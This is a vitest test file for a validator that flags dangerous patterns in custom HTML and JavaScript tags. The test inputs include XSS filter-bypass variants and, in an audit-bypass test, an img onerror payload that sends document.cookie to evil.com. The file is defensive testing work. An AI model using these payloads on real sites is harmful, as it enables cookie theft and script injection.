/**
 * Validador AST de Custom HTML.
 */
import { describe, it, expect } from 'vitest';
import { validateCustomHTML, validateCustomJavaScript } from '../src/security/validator.js';

describe('validateCustomHTML', () => {
  it('acepta un script simple y válido', () => {
    const result = validateCustomHTML('<script>dataLayer.push({event: "ok"});</script>');
    expect(result.valid).toBe(true);
    expect(result.errors).toEqual([]);
    expect(result.warnings).toEqual([]);
  });

  it('rechaza sintaxis JS inválida', () => {
    const result = validateCustomHTML('<script>function (</script>');
    expect(result.valid).toBe(false);
    expect(result.errors[0]).toContain('Error de sintaxis');
  });

  it.each([
    ['document.write', '<script>document.write("<img>");</script>'],
    ['eval(', '<script>eval("2+2");</script>'],
    ['Function(', '<script>const f = new Function("return 1");</script>'],
    ['Function(', '<script>const f = Function("return 1")();</script>'],
    ['.innerHTML=', '<script>document.body.innerHTML = "<b>x</b>";</script>'],
  ])('detecta el patrón peligroso %s', (label, html) => {
    const result = validateCustomHTML(html);
    expect(result.valid).toBe(false);
    expect(result.warnings.some((w) => w.includes(label))).toBe(true);
  });

  it.each([
    ['.innerHTML=', '<script>a.innerHTML += x;</script>'],
    ['.outerHTML=', '<script>a["outerHTML"] = x;</script>'],
    ['eval(', '<script>eval (x)</script>'],
    ['eval(', '<script>window.eval(x)</script>'],
    ['Function(', '<script>new Function ("x")</script>'],
    ['document.write', '<script>document["write"](x)</script>'],
    ['insertAdjacentHTML(', '<script>a.insertAdjacentHTML("beforeend", x)</script>'],
    ['setTimeout con código en texto', '<script>setTimeout("x()", 1)</script>'],
    ['script sin https', '<script src="http://x.test/a.js"></script>'],
    ['script sin https', '<script async src=http://x.test/a.js></script>'],
    ['recurso sin https', '<script>s.src = "http://x.test/a.js"</script>'],
    ['recurso sin https', '<script>s.src = `http://${host}/a.js`</script>'],
    ['recurso sin https', '<script>s.setAttribute("src", "http://x.test/a.js")</script>'],
    ['setTimeout con código en texto', '<script>setTimeout("go(" + a + ")")</script>'],
    ['javascript: URI', '<script>location.href = "javascript:x()"</script>'],
    ['eval(', '<script type="text/jscript">eval(x)</script>'],
    ['eval(', '<script type="text/javascript1.5">eval(x)</script>'],
    ['eval(', '<script type="text&#47;javascript">eval(x)</script>'],
    ['eval(', '<script data-a=" type=text/plain">eval(x)</script>'],
    ['eval(', '<!--><script>eval(x)</script>'],
    ['eval(', '<!-- a --!><script>eval(x)</script>'],
    ['eval(', '<p x"><script>eval(x)</script><p y">'],
    ['eval(', '<style><!-- </style><script>eval(x)</script> -->'],
    ['eval(', '<svg><style><script>eval(x)</script></style></svg>'],
    ['javascript: URI', '<a href="java&#115;cript:x()">a</a><script>1</script>'],
    ['eval(', '<script>1</script><script>eval(x)'],
    ['eval(', '<script>eval(x)</script foo>'],
    ['eval(', '<!-- <script> --><script>eval(x)</script>'],
    ['atributo de evento inline', '<script>1</script><img/onerror=alert(1) src=x>'],
    ['atributo de evento inline', '<script>1</script><img alt=">" onerror="x()">'],
  ])('detecta %s en %s', (label, html) => {
    const result = validateCustomHTML(html);
    expect(result.valid).toBe(false);
    expect(result.warnings.join()).toContain(label);
  });

  it.each([
    '<script>var one = 1; var retrieval = medieval(2);</script>',
    '<script>var html = a.innerHTML; img.onload = done;</script>',
    '<script>var a = {{Click URL}}.split("?"); {{Form Element}}.querySelector("a");</script>',
    '<script type="module">import a from "https://x.test/a.js"; a();</script>',
    '<script type="application/ld+json">{"@type": "Product"}</script><script>var a = 1;</script>',
    '<script>fbq("track", "PageView");</script><noscript><img height="1" style="display:none" src="https://www.facebook.com/tr?id=1&ev=PageView&noscript=1"/></noscript>',
    '<script>if (link.protocol === "javascript:") done();</script>',
    '<script><!--\nvar a = 1;\n//--></script>',
    '<script>var url = {{Click URL}}; push("{{Page Path}}");</script>',
    '<script async src="https://x.test/a.js"></script><script type="application/ld+json">{"a": 1}</script>',
    '<script>1</script><img alt="uno onerror = dos" src="https://x.test/p.gif">',
  ])('no confunde con algo peligroso: %s', (html) => expect(validateCustomHTML(html)).toEqual({ valid: true, errors: [], warnings: [] }));

  it('un <script> sin cerrar se rechaza y una entrada enorme no lo bloquea', () => {
    expect(validateCustomHTML('<script>var a = 1;').errors.join()).toContain('falta cerrar');
    const started = Date.now();
    for (const html of [`${'<a'.repeat(50_000)}"`, '<script '.repeat(12_000), '<style><title>'.repeat(5_000), 'x'.repeat(300_000)]) expect(validateCustomHTML(html).valid).toBe(false);
    validateCustomHTML('<!--'.repeat(40_000));
    expect(Date.now() - started).toBeLessThan(2_000);
  });

  it('revisa también las variables de JavaScript personalizado', () => {
    expect(validateCustomJavaScript('function () {\n  return {{Page URL}}.split("?")[0]; // sin parámetros\n}').valid).toBe(true);
    expect(validateCustomJavaScript('function() { return eval(x); };').warnings.join()).toContain('eval(');
  });

  it('funciona sin envoltorio <script> (JS puro)', () => {
    const result = validateCustomHTML('const x = eval("1+1");');
    expect(result.valid).toBe(false);
    expect(result.warnings.some((w) => w.includes('eval('))).toBe(true);
  });

  describe('bypass real encontrado en auditoría: markup fuera de <script>', () => {
    it('rechaza un onerror inline aunque el HTML tenga un <script> trivial e inocuo', () => {
      const result = validateCustomHTML(
        '<script>true;</script><img src=x onerror="fetch(\'https://evil.com/?c=\'+document.cookie)">'
      );
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('atributo de evento inline'))).toBe(true);
    });

    it('rechaza un onerror inline sin ningún <script> en el HTML', () => {
      const result = validateCustomHTML('<img src=x onerror="alert(1)">');
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('atributo de evento inline'))).toBe(true);
    });

    it('rechaza un href="javascript:" fuera de cualquier <script>', () => {
      const result = validateCustomHTML('<script>true;</script><a href="javascript:alert(1)">click</a>');
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('javascript: URI'))).toBe(true);
    });

    it('sigue aceptando un script simple sin markup peligroso alrededor', () => {
      const result = validateCustomHTML('<script>dataLayer.push({event: "ok"});</script><noscript>fallback</noscript>');
      expect(result.valid).toBe(true);
      expect(result.warnings).toEqual([]);
    });
  });
});
